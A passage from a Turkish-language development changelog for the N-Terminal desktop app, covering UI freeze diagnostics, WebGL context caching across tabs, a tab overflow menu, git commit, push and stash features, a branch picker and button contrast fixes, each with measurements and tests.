([`components/HealthPanel.tsx`](src/components/HealthPanel.tsx),
[`lib/health.ts`](src/lib/health.ts)) iki ayrı yoldan geçen iki sonda
gösteriyor — görev kuyruğu (`setTimeout` sapması, çizimden bağımsız) ve çizim
döngüsü (`requestAnimationFrame` boşluğu, GPU'ya bağlı):

| Görev kuyruğu | Çizim | Anlamı |
|---|---|---|
| takılıyor | takılıyor | Ana iş parçacığı bloke: JavaScript, React, xterm |
| temiz | takılıyor | Çizim hattı: WebView2 / GPU / birleştirici |
| temiz | temiz | Donma arayüzde değil |

Takılmalar (≥250 ms) zaman damgasıyla halka tamponda tutuluyor: **donmuş bir
uygulamada kullanıcı Ayarlar'ı açamaz**, kayıt sonradan okunmalı. Yanında
sekme başına biriken durum sayaçları var (tampon satırı, işaretçi, dekorasyon,
blok) — kalan hipotez bu ve hangisinin büyüdüğü görülmeden doğru yeri aramak
tahmindir.

**İki yanlış sondaj yazıldı ve ölçümle atıldı** — ikisi de aynı hatanın iki
yüzü, panelin yanlış tarafı suçlaması:

1. Birleştirici, compositor'da koşan bir CSS animasyonunun `currentTime`ından
   okunuyordu. Ana iş parçacığı bilerek 900 ms bloke edildiğinde animasyon da
   889 ms geride görünüyordu: `Animation.currentTime` belge zaman çizelgesine
   bağlı ve o da kare başına bir kez ilerliyor, yani iki sayı aynı şeyi
   ölçüyordu.
2. Takılmanın kuyruk değeri kayıt anındaki son sapmaydı ve "çizim 915 ms ·
   kuyruk 0 ms" yazıyordu — sebebi tümüyle JavaScript olan bir donmayı çizime
   yıkıyordu. Sebep sıralama: bloklanma bitince gecikmiş rAF ile gecikmiş
   `setTimeout` birlikte kuyruğa giriyor ve rAF önce koşabiliyor. Değer artık
   takılmanın kapsadığı aralıktan geriye okunuyor (`maxDriftIn`) ve 150 ms
   sonra dolduruluyor.

**Yanında düzeltilen sızıntı.** `closeTab` yalnızca `running` haritasını
temizliyordu; `exited`, `inputSignals`, `runLinks`, `scrollAtBottom` ve
`sessionEpoch` kapanan sekmenin anahtarını sonsuza dek taşıyordu
(`dropTabKeys`). Küçük değerler ama uygulama günlerce açık kalıyor.

Testler: `lib/health.test.ts` (yüzdelikler, halka tampon, aralık okuması),
`store/dropTabKeys.test.ts`. Canlı doğrulama: ana iş parçacığı 900 ms bloke
edildiğinde panel `çizim 912 ms · kuyruk 886 ms` yazıyor — ikisi birden, yani
doğru taraf.

**Açık:** belirti hâlâ yeniden üretilmedi. Sıradaki adım kullanıcının KURULU
uygulamasında uzun bir oturum boyunca panelin okunması; geliştirme örneği
yeniden yüklendikçe kayıt sıfırlanıyor.

### 1.15 Sekme geçişi ağır komutlar altında yavaşlıyordu

**Bildirilen hata:** "sekmeler arası geçişte yavaşlıyor, `ng build` `dotnet
run` gibi komutları çalıştırınca."

**Ölçüm.** Altı sekme, dördünde kesintisiz çıktı akarken geçiş 50-84 ms ve
geçiş başına en büyük kare boşluğu 70 ms — her sekme değişiminde üç-dört kare
düşüyor. Örnekleme profili (CDP `Profiler`, 18 geçiş, 5,5 sn) sebebi isimle
verdi:

| İş | Süre |
|---|---|
| genel bakış sütununun `onRender` işleyicisi (`clientHeight` okuyup yerleşimi zorluyor) | 990 ms |
| `createRow` — DOM oluşturucu satır kuruyor | 263 ms |
| `replaceChildren` | 189 ms |
| `getContext` — WebGL bağlamı kuruluyor | 144 ms |
| `_measure` — karakter ölçüsü | 141 ms |
| `handleResize` + `getShaderParameter` (WebGL kurulumu) | 129 ms |

**Kök neden:** bağlam SEKME BAŞINA DEĞİL ODAK BAŞINA veriliyordu. Odağı
kaybeden terminalin WebGL eklentisi bırakılıyor, xterm onun yerine sıfırdan
DOM oluşturucu kuruyor; odağı alanda ters yönde aynı iş. Yani her geçiş iki
oluşturucu kurulumu ödüyordu. Bedeli geçişte de bitmiyor: DOM oluşturucuyla
çizilen gizli terminaller kare başına DOM'u değiştiriyor ve bu, genel bakış
sütununun her çizimdeki `clientHeight` okumasını gerçek bir yerleşim hesabına
çeviriyor — listenin başındaki 990 ms buradan.

**Çözüm:** bağlam artık odakla gelip gitmiyor; görünür olana veriliyor ve
tavan (`MAX_WEBGL = 8`) zorlamadıkça KALIYOR. Görünmez olan bağlamını
bırakmıyor, yalnızca sırada geriye atılıyor (ilk kurban). Sıralama saf ve
ayrı: [`lib/webglLru.ts`](src/lib/webglLru.ts).

**A/B (aynı yük, iki sekme arası 12 geçiş):**

| | Geçiş süresi (ortanca / en büyük) | Geçişin blokladığı kare |
|---|---|---|
| Eski (odakla gelip giden bağlam) | 59 / 68 ms | 50 / 64 ms |
| Yeni (kalıcı bağlam, tavan 4) | 34 / 50 ms | 22 / 45 ms |

Profilde boşta geçen süre **%24,8 → %59,7**.

**Tavan neden sekiz.** Yayın derlemesinde (beş sekme, dördünde çıktı) dört ile
geçişler 27-33 ms ve kare düşmüyor, ama tavanın dışında kalan beşinci sekmeye
ilk geçiş **233 ms** sürüyor (tek karede 231 ms blok): bağlam o sekme için
sıfırdan kuruluyor. Kullanıcının çalışma alanı altı sekme, dolayısıyla sekiz
bu uçurumu gerçek kullanımda tümden kaldırıyor ve motorun ~16 sınırının
yarısında kalıyor. Uçurum yok olmuyor, dokuzuncu sekmeye taşınıyor.

Yayın derlemesi ayrıca hata ayıklamadan belirgin hızlı: iki sekme arası
ortanca **33 ms**, en büyük 34 ms, kare boşluğu 17-18 ms.

Testler: `lib/webglLru.test.ts` (sıraya alma, geriye atma, kimin düştüğü,
istek yapanın asla düşmemesi).

---

### 1.16 Sığmayan sekmelere ulaşmanın bir yolu yoktu

**Bildirilen hata:** "çok fazla sekme ekleyince sığmayınca bir ok işaretiyle
görünmeyen sekmeleri görüntüleyebilmeliyim."

Şerit `overflow-x: auto` ama kaydırma çubuğu bilinçli olarak gizli
(`.tabbar-strip`). Sonuç: taşan sekmelere yalnızca fare tekerleğiyle
ulaşılıyordu ve ekranda daha sekme olduğuna dair hiçbir işaret yoktu —
kullanıcı için o sekmeler yok demekti.

**Eklenen:** şerit taştığında sekme çubuğunun sağında bir ok + gizli sekme
sayısı; tıklayınca grubun TÜM sekmeleri listeleniyor, etkin olan işaretli.
Ölçülen: 14 sekmeyle 1320px'te "7", 1920px'te "2", sığdığında düğme hiç
çizilmiyor.

Üç karar ve gerekçesi:

- **Ok aşağı, sağa değil.** Gizli sekmeler şeridin iki yanında da olabiliyor;
  sağa bakan ok yanlış yön iddia ediyordu.
- **Sayı düğmenin üstünde.** "İki sekme daha var" bilgisi basmadan önce
  görünmeli, yoksa kullanıcı menüyü açıp kapatarak öğreniyor.
- **Listede grubun tümü var, yalnızca gizliler değil.** Hangilerinin gizli
  olduğu kaydırma konumuna bağlı; tam liste tek ve öngörülebilir bir cevap.

Menü satırlarına **ayırt edici ipucu** eklendi (`tabSubtitle`: çalışan komut
ya da klasör): kabuk başlığı kullanıcı adı olduğu için sekiz satır da
"nurullah.yayan" görünüyordu ve listenin var olma sebebi tam olarak doğru
sekmeyi bulmak. `ctx-hint` bu yüzden `flex: none` olmaktan çıktı — uzun ipucu
adı "Porta…", "P…" diye eziyor, birkaç satırda tümden kaybettiriyordu.

Testler: `lib/tabOverflow.test.ts` (yarı eşiği, iki yandan kırpılma,
ölçülemeyen sekme, hepsi sığdığında sıfır).

### 1.17 Değişiklikler panelinde commit ve push

**İstek:** "proje içerisinde git repoda bir değişiklik varsa değişiklikleri
gösterdiğimiz bir yapı var N-Terminal içerisinde. Bu yapıda dosyaları commit ve
push edebileceğimiz bir yapı istiyorum."

**Eklenen:** satır başına "commit'e ekle" kutusu (üç hâl: işaretli, işaretsiz,
kısmen), toplu kutu, ileti alanı, Commit ve Push
([`GitCommit.tsx`](src/components/GitCommit.tsx)); Rust'ta `stage`, `unstage`,
`commit`, `push` ([`git.rs`](src-tauri/src/git.rs)); saf kurallar
[`lib/gitStage.ts`](src/lib/gitStage.ts). Kullanıcıya dönük anlatım
[`docs/ozellikler.md`](docs/ozellikler.md)'de.

Kararlar (gerekçelerin tamamı kodun yanında):

- **Git doğrudan çağrılıyor, kabuğa yazılmıyor.** Dal geçişi kabuğa yazılıyor
  (tek satır, geri dönüşü bir adım). Commit'in iletisi var, hangi dosyaların
  girdiği listede görünmeli ve sonucu ("reddedildi", "kanca başarısız") ekranda
  kalmalı; kabuğa yazmak kabuğun boşta olmasını şart koşardı.
- **Hata bildirimde değil kutunun içinde, kalıcı.** Toast 3,2 saniye; bir kanca
  ya da reddedilen push çıktısı bu sürede okunmaz. Metin git'in kendisi ve
  **stderr + stdout birlikte**: `git commit` "commit edilecek bir şey yok"
  iletisini STDOUT'a yazıyor (ölçüldü, stderr boş).
- **`commit` yalnızca indeksi alır** (`-a` yok) ve **kancalar atlanmaz**
  (`--no-verify` yok): kutular tam olarak neyin gireceğini gösteriyor; kancayı
  kullanıcı koymuş.
- **Push etiket göndermez.** `--no-follow-tags`. Ölçüldü: `push.followTags=true`
  iken yalın `git push` yerelde duran açıklamalı etiketi de uzağa itiyor, bayrak
  bunu yapılandırmaya rağmen engelliyor. Bu depoda `v*` etiketi itmek yayın
  (`build.yml` `yayin` işi) ve yerelde uzağa gitmemesi gereken bir
  `trailer-oncesi-yedek` etiketi duruyor. Zorla itme hiç yok.
- **Yukarı akışı olmayan dal "Yayınla"** (`push -u origin HEAD`). `[gone]` (uzak
  dal silinmiş) yukarı akış sayılmıyor: silinmiş bir dala gönderilmez, dal
  yeniden oluşur. Hiç commit yoksa (`unborn`) ve ayrık HEAD'de düğme kapalı.
- **Fark `HEAD`e karşı.** Ölçülen hata: panel `git diff -- dosya` çalıştırıyordu,
  o da çalışma ağacını İNDEKSLE karşılaştırıyor; dosya sahnelenince fark 0
  satır çıkıyor ve satır "Gösterilecek fark yok" diyordu. `HEAD`e karşı fark
  sahnelenmiş, sahnelenmemiş ve karışık (`MM`) durumun hepsinde toplam
  değişikliği veriyor; commit'siz depoda `--cached`e düşülüyor.
- **Satır anahtarı yalnızca yol** (eskiden `durum + yol`). Kutuya basmak durumu
  değiştiriyor; satır sökülüp kurulunca açık bağlam kayboluyor, fark yeniden
  isteniyor ve klavyeyle Boşluk'a basanın odağı yok oluyordu. Fark isteğinin
  anahtarı da ham durum değil `diffKind`: sahnelemek içeriği değiştirmiyor.
- **Yazma işlemleri tek sırada** (`gitWrite`, `useStore.ts`). Rust'taki
  `INDEX_LOCK` iki `git add`in `index.lock` yüzünden çakışmasını önlüyor ama
  SIRA garantisi vermiyor: aynı dosyaya art arda "ekle" ve "çıkar" ters
  sırada koşarsa son durum bastığının tersi olur. Kuyruk bir işlemin hatasında
  kilitlenmiyor; her işlem bitince (hata da olsa) depo tazeleniyor.
- **Rust komutları `async` + `spawn_blocking`.** Eşzamansız olmayan komut Tauri'de
  ana iş parçacığında koşuyor: push bir ağ isteği, commit kullanıcının
  kancalarını çalıştırıyor. Hiçbiri pencereyi dondurmamalı.
- **İleti taslağı depoda** (`ui.gitDrafts`, anahtar deponun kökü). Panel sekmesi
  değişince bileşen sökülüyor; yerel durum olsaydı yarım ileti kaybolurdu.
  Commit atılamazsa ileti korunuyor.

Ölçülen dört git davranışı, hepsi `git_tests.rs`'te gerçek depoyla sınanıyor:

- `restore --staged` commit'siz depoda "could not resolve HEAD" ile düşüyor →
  indeksten çıkarma `reset -q`.
- Yeniden adlandırmada yalnızca yeni adı çıkarmak eski adın "silindi" kaydını
  indekste bırakıyor → `GitChange::orig_path`, ikisi birlikte gidiyor.
- `git add -- "[a].txt"` `a.txt`yi de ekliyor (köşeli parantez karakter sınıfı) →
  `--literal-pathspecs`.
- `git status` ASCII dışı yolları sekizlik kaçışla veriyor
  (`"\303\247al..."`) → `-c core.quotepath=false`. Bu **mevcut** diff, geri alma
  ve dosya açma işlemlerini de düzeltiyor: Türkçe harfli bir dosya adında
  hiçbiri çalışmıyordu (yol `git`in bulamadığı bir dizeydi).

**Doğrulama.** Rust: gerçek depolar ve gerçek `bare` uzak, ağa çıkmıyor.
Arayüz: `lib/gitStage.test.ts`, `components/gitCommit.test.tsx`,
`store/gitWrite.test.ts`. `lib/ipcContract.test.ts` TS'in çağırdığı her Rust
komutunun kayıtlı olduğunu ve argüman adlarının tuttuğunu denetliyor — arayüz
testleri IPC'yi taklit ettiği, Rust testleri arayüzü bilmediği için başka hiçbir
test "komut adında yazım hatası" sınıfını görmüyor.

Her koruma kaynakta bozulup ilgili testin düştüğü görülerek doğrulandı (Rust 15,
arayüz 38 mutasyon). Bu denetim iki testin aslında bir şey yakalamadığını
çıkardı: "commit ATMIYOR" testleri eşzamanlı `expect` yapıyordu ama commit
kuyrukta mikro-görev olarak `api`ye gidiyor (§3), ve "ikinci basış yok sayılıyor"
testleri ilk işlem SÜRERKEN sayıyordu, oysa koruma kalksa da ikinci işlem
kuyrukta bekliyor. Gerçek arayüz sahte IPC'li bir tarayıcı harness'inde
(`?t=` tuzağı için §3) tıklanarak da denendi; orada dal seçicinin yeniden
konumlanmaması hatası ortaya çıktı (§1.18).

### 1.18 Dal seçicide uzak dallar ayrı bir bölümde

**Bildirilen sorun:** "branch'leri gösteriyoruz, bu gösterdiğimiz yerde remote
origin'ler de geliyor. Bu da karışıklığa sebebiyet veriyor. Yerel olanlar
gözüksün, bir de collapse gibi bir şey olsun, remote göstermesi için kişi
açmak isterse gelsin."

**Yapılan:** yerel dallar üstte, başlıksız; `git fetch` ile gelen uzak dallar
sayıyla birlikte "Uzak dallar" başlığının altında ve varsayılan **kapalı**.
Kuralların tamamı [`pickerRows`](src/lib/branches.ts) içinde:

- **Arama katlamayı eziyor.** Uzak dallar zaten fetch sonrası bir dalı
  bulabilmek için listeleniyor; kapalı bölümün içindeki eşleşmeyi göstermemek
  aramanın yalan söylemesi demek. Aramada başlık basılamayan düz etiket, sayı
  yalnızca eşleşenleri sayıyor.
- **Gösterilecek yerel dal yoksa bölüm açık ve düz:** katlayacak başka bir şey
  yok.
- **Başlık klavyeyle gezilebilir** (alt ok, Enter açıp kapatıyor); düz etiket
  gezilmiyor (Enter'ın yapacağı bir şey yok).
- **Açık/kapalı durumu depoda** (`ui.branchRemotesOpen`): seçici her kapanışta
  sökülüyor, yerel durum olsaydı uzak dallara bakan her açışta yeniden açardı.
  Uygulama her açılışta kapalı başlıyor.
- **Vurgulanan satır yalnızca klavyede kaydırılıyor:** fareyle üzerine gelinen
  satırı kaydırmak listeyi imlecin altından kaydırıp yeni bir `mouseenter`
  üretiyordu.

**Gözle bulunan hata:** panelin konumu yüksekliğinden hesaplanıyor
(`anchorAbove`) ve yalnızca liste yüklenince koşuyordu. "Uzak dallar" açılınca
panel 120px'ten 340px'e büyüyüp alt kenarı rozetin üstüne biniyor ve satırları
ekran dışına taşıyordu. Şimdi satır sayısı değişince de yeniden yerleşiyor
(arama da aynı sebeple: süzülen liste kısalınca panel rozetten uzakta asılı
kalıyordu). jsdom'da yerleşim olmadığı için test yalnızca NE ZAMAN
çağrıldığına bakıyor; gerçek konumu yalnızca göz doğruladı.

Testler: `lib/branches.test.ts` (kurallar), `components/branchPicker.test.tsx`
(tıklama, klavye, arama, durumun hatırlanması, yeniden yerleşim).

**Çok sayıda dalda — önce ölçüldü, sonra düzeltildi.** Soru: "çok fazla dal olursa
performans sorunu olur mu?" Sentetik depoda ölçüldü (macOS, sıcak önbellek, her
dal AYRI commit'te — aynı commit'e işaret etselerdi sıralama bedava görünürdü;
arayüz üretim derlemesi, Chromium, boyama hariç):

| uzak dal | git, paketli ref | git, `fetch` sonrası | git, yalnızca yerel | bölümü açmak | aramada ilk harf |
|---|---|---|---|---|---|
| 2.000 | 32 ms | 66 ms | 15–19 ms | 62 ms | 49 ms |
| 10.000 | 51 ms | 356 ms | 13–14 ms | 510 ms | 402 ms |
| 50.000 | 634 ms | 8 sn | 29–56 ms | ölçülmedi | ölçülmedi |

"`fetch` sonrası" = her ref ayrı dosya; `git gc` / `pack-refs` onları paketliyor.

- **Çizim tavanı** (`SECTION_ROW_LIMIT` = 200). Darboğaz çizimdi: süzme 0,6 ms,
  IPC ayrıştırma ~0; 10 bin dalda her ok tuşu 45 ms, 90 bin DOM öğesi. Bölüm en
  fazla 200 dal çiziyor, kalanını "N dal daha — aramayı daraltın" satırı sayıyor;
  başlıktaki sayı yine TAMAMI. Tavanla 10 bin dalda açmak 5 ms, ilk harf 6 ms, ok
  tuşu 0,7 ms (50 bin: 6 / 10 / 0,8 ms).
- **`git_branches` `async` + `spawn_blocking`.** Süreyi kısaltmıyor, ana iş
  parçacığını bırakıyor: Tauri'nin makrosu `async` olmayan komutu IPC'yi işleyen
  iş parçacığında satır içi koşuyor (kaynaktan doğrulandı).
- **İki aşamalı yükleme** (`remotes: false`, `REMOTES_GRACE_MS` = 150 ms). Yerel
  dallar uzak dal sayısından bağımsız okunuyor. Tam liste 150 ms içinde gelirse
  tek seferde çiziliyor (çoğu depo; iki aşama orada yalnızca titreme olurdu);
  gelmezse yerel dallar hemen, uzak başlığı "…" ile. Okunurken arama "Dal
  bulunamadı" demiyor: henüz bilmiyoruz. Eski bir ikili `remotes`'u tanımayıp
  her şeyi dönse de (arayüz HMR'la yenilenip Rust yeniden başlatılmadan) ilk aşama
  yalnızca yerel dalları gösteriyor.

Kazanç getirmediği ölçülenler: `--count` sıralamadan SONRA uygulanıyor;
commit-graph `committerdate` sıralamasını hızlandırmadı. `git_fingerprint` ile
önbellek de olmaz: yalnızca `HEAD` ve `index`'e bakıyor, `fetch` ikisine de
dokunmuyor ve liste bayatlardı. Ölçülmeyenler: Windows ve Defender (ref dosyası
okuma orada daha yavaş olabilir), soğuk önbellek, boyama.

Testler: `lib/branches.test.ts` (tavan, bekleme hâli), `components/branchPicker.test.tsx`
(DOM'daki satır sayısı, iki aşama sahte zamanlayıcıyla, düşen okuma, eski ikili),
`git_tests.rs` (`yerel_okuma_uzak_dallari_getirmiyor`). Hepsi kaynak bozularak
doğrulandı: 9 mutasyon, 9'u da yakalandı.

### 1.19 Stash

**İstek:** "bir de stash yapısı ekleyebilir miyiz? IntelliJ, WebStorm'daki gibi.
Kişi istediklerini stash atsın, isimlendirebilsin, stash'ı açsın." Ardından üç
düzeltme: "Değişiklikler default olarak hepsi kapalı gelsin", "Değişiklikler
listesinde neler seçiliyse Stash'a bastığımda onlar seçili gelsin, kişi isterse
değiştirsin; burada da dosya path'i gizli gelsin, checkbox ile isterse açsın" ve
"farkta sağa kaydırınca zemin rengi bir yerde kesiliyor".

**Eklenen:** Rust'ta `stashes`, `stash_files`, `stash_diff`, `stash_push`,
`stash_apply`, `stash_drop`, `stash_count` ([`git.rs`](src-tauri/src/git.rs)); üç
okuma komutu senkron, üç yazma komutu `async` + `spawn_blocking`. Arayüzde
[`StashDialog.tsx`](src/components/StashDialog.tsx) (ad + dosya seçimi),
[`StashSection.tsx`](src/components/StashSection.tsx) (liste, uygula, sil, içerik),
[`StashDiff.tsx`](src/components/StashDiff.tsx) (salt okunur fark), saf kurallar
[`lib/gitStash.ts`](src/lib/gitStash.ts); `useActiveGit` ve `useLabel` ortak
olduğu için [`gitShared.tsx`](src/components/gitShared.tsx)e taşındı (aksi hâlde
`GitChanges` ile stash bileşenleri birbirini içe aktarırdı). Kullanıcıya dönük
anlatım [`docs/ozellikler.md`](docs/ozellikler.md)'de.

Kararlar (gerekçelerin tamamı kodun yanında):

- **Dördüncü sekme değil, Değişiklikler'in içinde bölüm.** İlk hâli sekmeydi;
  gözle bakınca sekme şeridi (~326px) ile sağdaki üç simge (~96px) varsayılan
  390px'te dört etiketi de kırpıyor, 260px'te kapatma çarpısını panelin dışına
  itiyordu. Dört etiketi kırparak sığdırmak mümkündü ama okunmaz olurdu; sorun
  kaynağında çözüldü: stash zaten değişikliklerle aynı konu ve "Stash'e at" düğmesi
  de orada. (Ölçüm aynı zamanda eski bir hatayı gösterdi: üç sekmeyle bile panel
  ~345px'in altına inince çarpı panelden taşıyordu. Şerit ve sekmeler artık
  daralıyor, etiket `…` ile kısalıyor: `.panel-tab-label`, `min-width: 0`;
  varsayılan 390px'te hiçbir şey kırpılmıyor.) Bölüm listenin
  **en üstünde**, başlık depo varken **her zaman** görünüyor (temiz ağaçta stash
  uygulamak en sık an ve o zaman liste "değişiklik yok"tan başka bir şey
  göstermez), sayaç yalnızca stash varken, varsayılan **kapalı** (`ui.stashOpen`,
  depoda: bileşen sekme değişince sökülüyor).
- **Pencere listedeki seçimle açılıyor.** Listedeki kutu `git add` demek; seçim =
  indekste bir şeyi olan dosyalar (`initialSelection`), kısmen eklenmiş (`MM`)
  dâhil. Hiçbiri işaretli değilse seçim **boş** — "hepsini al" varsayılmıyor: ilk
  Enter'la yanlışlıkla her şeyi kenara atmak, boş seçimin bir tık maliyetinden
  pahalı. Pencere ondan sonra **kendi** seçimini taşıyor ve listedeki kutulara
  dokunmuyor (ilk hâli hepsini seçili açıyordu; istek üzerine değişti).
- **Klasör yolu gizli, kutu ortak ayara bağlı** (`ui.gitShowPaths`): listedeki
  klasör düğmesiyle aynı ayar, yani bir yerde açılan öbüründe de açık.
- **Takipsiz dosya seçilince `-u` kendiliğinden.** git onsuz tüm seçimi "pathspec
  did not match" ile düşürüyor; ayrı bir kutu yalnızca "neden hata verdi"yi
  sordururdu.
- **Silmek her zaman sorar, uygulamak sormaz.** Silinen stash'in karması yalnızca
  `git fsck` ile bulunur; uygulamada içerik silinmiyor, çalışma ağacına taşınıyor.
  "Uyguladıktan sonra sil" ve "İndeksi geri yükle" kutuları varsayılan **kapalı**;
  çakışmada git stash'i zaten silmiyor.
- **Kutular başlıktaki ayar simgesinin küçük penceresinde** (istek: "Stash altında
  2 checkbox var; sayacın soluna ayar ikonu koyalım, basınca küçük bir tooltip
  içinde çıksın"). Önce açık bölümün üstünde duruyor ve her açılışta yer
  kaplıyordu. Yapı: satır bir `div` (tıklamak açıp kapatıyor), gerçek düğme
  `stash-toggle`, sonra simge, sonra sayaç. Satırın kendisi düğme olamaz çünkü
  içinde ayar düğmesi var (iç içe düğme geçersiz ve tıklamalar karışıyor; aynı
  sebeple `.git-head`); tıklama satıra kabarcıklanıyor, TEK işleyici orada, simge
  ve pencere kabarcığı kesiyor. Pencere simgeye değil **satıra** göre
  konumlanıyor (`position: absolute`, `max-width: calc(100% - 16px)`): simge
  panelin sol yarısında, simgeye göre açılsa en dar panelde (260px) sağa
  taşardı. Dışarı basınca ve `Esc` ile kapanıyor (`Esc` yakalanıyor, yoksa genel
  kısayol başka bir örtüyü kapatırdı), odak simgeye dönüyor, açılırken ilk
  kutuya geçiyor. **Kutular gizli olduğu için bir seçenek açıkken simge
  vurgulu** (`icon-btn on`): "uyguladıktan sonra sil" geri dönüşü olmayan taraf,
  sessizce etkin kalmamalı.
- **Liste okunamazsa hata gösteriliyor, "Stash yok" denmiyor.** İlk hâli hatayı
  yutup boş liste çiziyordu (bkz. §3, eski Rust ikilisi).
- **Kimlik karma, işlem anında `stash@{n}`e çözülüyor.** `apply` ham karmayı kabul
  ediyor ama `pop` ve `drop` etmiyor; sıra numarası başka bir stash eklenince
  kayar, o yüzden karma → `stash list` ile işlemin hemen öncesinde çözülüyor.
- **Sayaç süreç başlatmadan**: `logs/refs/stash` dosyasının satır sayısı (worktree'de
  ortak dizin, `commondir` dosyası). Durum imzası (`fingerprint`) stash günlüğünü
  de izliyor, yani terminalden atılan bir `git stash` panelde kendiliğinden
  görünüyor.

Ölçülen git davranışları, hepsi `git_tests.rs`te gerçek depoyla sınanıyor:

- `git stash push` değişiklik yoksa **0 koduyla** çıkıyor ("No local changes to
  save"); `refs/stash` öncesi/sonrası karşılaştırılıyor.
- Takipsiz yol `--include-untracked` olmadan "pathspec did not match" ile düşüyor.
- **Sahnelenmiş silme ve sahnelenmiş yeniden adlandırmanın eski adı indekste yok**:
  `stash push -- yol` düşüyor → önce `reset -q --`, hata olursa
  `rm --cached --ignore-unmatch` ile geri yükleniyor.
- Çakışmada `apply`/`pop` 1 ile çıkıyor, dosyalar `UU`, stash **kalıyor**.
- `--index` sahnelenmişi `MM` olarak geri getiriyor (yoksa ` M`).
- Takipsiz dosyalar stash'in **üçüncü ebeveyninde** (`S^3`); yeniden adlandırma farkı
  için iki yol da gerekiyor.
- Git kendisi çok satırlı ileti günlüğünü tek satıra indiriyor.

**Varsayılan kapalı liste (istek üzerine).** `ui.gitCollapsed` (kapalılar)
`ui.gitExpanded`e (açılanlar) çevrildi. Kazanç: fark yalnızca açık satır için
isteniyor, yani elli dosyalık değişiklik elli `git diff` ile başlamıyor. **Yan
etki, bilinçli:** `+N -M` sayacı farkla birlikte çiziliyor; kapalı satır için
fark istenmediğinden sayaç satır **açılana kadar görünmüyor**. Hepsi görünsün
istenirse tek bir `git diff --numstat` yeter (§2.5).

**Fark zemini hatası.** `.diff-line` blok olduğu için satır genişliği kaydırma
alanının GÖRÜNEN genişliğiydi; sarmayan uzun metin kutunun dışına taşıyor ve
eklenen/silinen zemin orada bitiyordu (ölçülen: 370px satır, 2019px kaydırma
alanı). `.git-diff` tek sütunlu ızgaraya çevrildi: sütun en uzun satıra kadar
genişliyor ve bütün satırlar aynı genişlikte (ölçülen: 2029 / 2029). `min-width:
max-content` denenmedi: her satırı KENDİ boyuna getirir, zeminlerin sağ kenarı
tırtıklı olur. Boşluk şeridi `contain: inline-size` taşıyor: kapsayan işlev adı
(80 karaktere kadar) sütunu genişletip kod sığarken bile yatay kaydırma
çıkarırdı. jsdom yerleşim hesaplamadığı için `styles/layout.test.ts` yalnızca bu
KURALLARI bağlıyor; ölçüm tarayıcıda yapıldı.

**Doğrulama.** Rust: gerçek depolar; ~50 stash testi, biri kullanıcının bildirdiği
durumun birebir kopyası (`kullanici_senaryosu_…`: biri `M `, biri `A ` iki dosya
seçili, başka dosyalar ellenmemiş, yol boşluklu ve klasörler iç içe, geri
getirmede `--index`). Arayüz:
`components/stashDialog.test.tsx`, `stashSection.test.tsx`, `stashOverlay.test.ts`,
`lib/gitStash.test.ts`, `store/gitWrite.test.ts` (stash işlemleri de aynı yazma
kuyruğunda), `components/GitChanges.test.tsx` (kapalı gelme, farkın yalnızca
açılınca istenmesi). Her koruma kaynakta bozulup ilgili testin düştüğü görülerek
doğrulandı; bu tur 28 mutasyon denendi ve biri ayakta kaldı: `stashOpen`
**varsayılanı** (testler durumu açıkça kuruyordu, varsayılan hiç sınanmıyordu).
Aynı sınıftan `gitExpanded` varsayılanı için de `getInitialState` testi eklendi ve
mutasyonu doğrulandı. Gerçek arayüz sahte IPC'li tarayıcı harness'inde tıklanarak
denendi: pencere açılışı ve seçimi, klasör yolu kutusu, stash'e atma, liste,
içerik, uygulama + pop, silme onayı, çakışma hatası, kaydırılmış farkta zemin.
Gözle iki yerleşim hatası bulundu: dört sekme (yukarıda) ve stash tarih metninin
eylem simgelerinin üstüne binmesi (`.stash-meta` artık kırpılabiliyor; ad dar
panelde bile en az 48px kalıyor).

### 1.20 Dolgulu düğmelerde beyaz yazı

**Bildirilen:** "Commit butonundaki text color yanlış gibi bakar mısın." Gerçek
pencerenin commit kutusu bölge yakalamasıyla okundu: One Half Dark'ta etkin Commit
açık mavi (`#61afef`) zeminde koyu lacivert (`#0b0f14`) yazı; devre dışıyken
`opacity: 0.4` zemini ve koyu yazıyı birlikte solduruyor, yazı zemine karışıyor
(2,5:1). Ortada bir hata yoktu: kural (`onColor`, karşıtlığı yüksek olan) tam bunu
üretiyordu ve beyaz yazı bu zeminde 2,4:1 verirdi. "Yanlış"ın ne olduğu belli olmadığı
için üç seçenek yan yana çizilip kullanıcıya bırakıldı (şimdiki / beyaz yazı /
yalnızca devre dışı düzelsin); kullanıcı **2. seçeneği** seçti.

**Yapılan:** [`filledColors()`](src/lib/contrast.ts): metin BEYAZ, zemin vurgunun
beyaza 4,5:1 verecek kadar koyulaştırılmış hâli (`ensureContrast(vurgu, "#ffffff")`,
ton korunuyor). Tema uygulanırken `--accent-solid`, `--accent-fg`, `--accent-chip`
(ve yıkıcı için `--err-solid`, `--err-fg`) yazılıyor; `button.primary` zeminini
`--accent-solid`den alıyor. One Half Dark: `#61afef` → `#447ba7`.

Kararlar:

- **`--accent` yüzeyde metin olarak açık kalıyor, dolgu için AYRI değişken.** Aynı renk
  hem koyu yüzeyde okunacak kadar açık hem beyaz yazıya zemin olacak kadar koyu
  olamaz. Açık temalarda vurgu zaten koyu: `--accent-solid` = `--accent`.
- **Çamurlaşma sınırı:** koyulaşmış zeminin parlaklığı vurgunun en az %35'i olmalı;
  değilse (sarı gibi çok açık renk) eski kurala düşülüyor (zemin aynen, yazı `onColor`).
- **Hover/active zemini KOYULAŞIYOR** (siyaha karışım, %88 / %76). Açıklaştırmak beyaz
  yazının karşıtlığını 4,5'in altına indirirdi: zemin zaten sınırda.
- **Devre dışı: `opacity` yok**, soluk zemin (vurgunun %30'u, saydam) + açık gri yazı
  (tema metninin %65'i). Ölçüm: en az 3:1 dört temada iki yüzeyde. %60 denendi,
  Solarized Açık 2,999'da kaldı.
- **Sayaç hapı yazının TERSİ renkten** (`--accent-chip`): beyaz yazıda koyu hap. Yazıyla
  aynı tonda hap (önceki hâli) beyaz yazıda sayıyı 2,9:1'e düşürüyordu.
- **Yıkıcı düğme de aynı kurala girdi** ("tüm dolgulu düğmeler değişir" seçeneği
  gösterilmişti). Koyulaşan kırmızı One Half Dark'ta biraz mat.

**Gözle bulunan hata:** devre dışı yıkıcı düğme soluk zeminde BEYAZ yazı taşıyordu (açık
temada ~1,9:1): `button.primary.destructive` ile `button.primary:disabled` AYNI özgüllükte
(0,2,1) ve yıkıcı kural dosyada SONRA geliyor, yani yazı rengini o veriyordu. Yazı rengi
`destructive:disabled` kuralına da yazıldı (özgüllük 0,3,1) ve testle bağlandı.

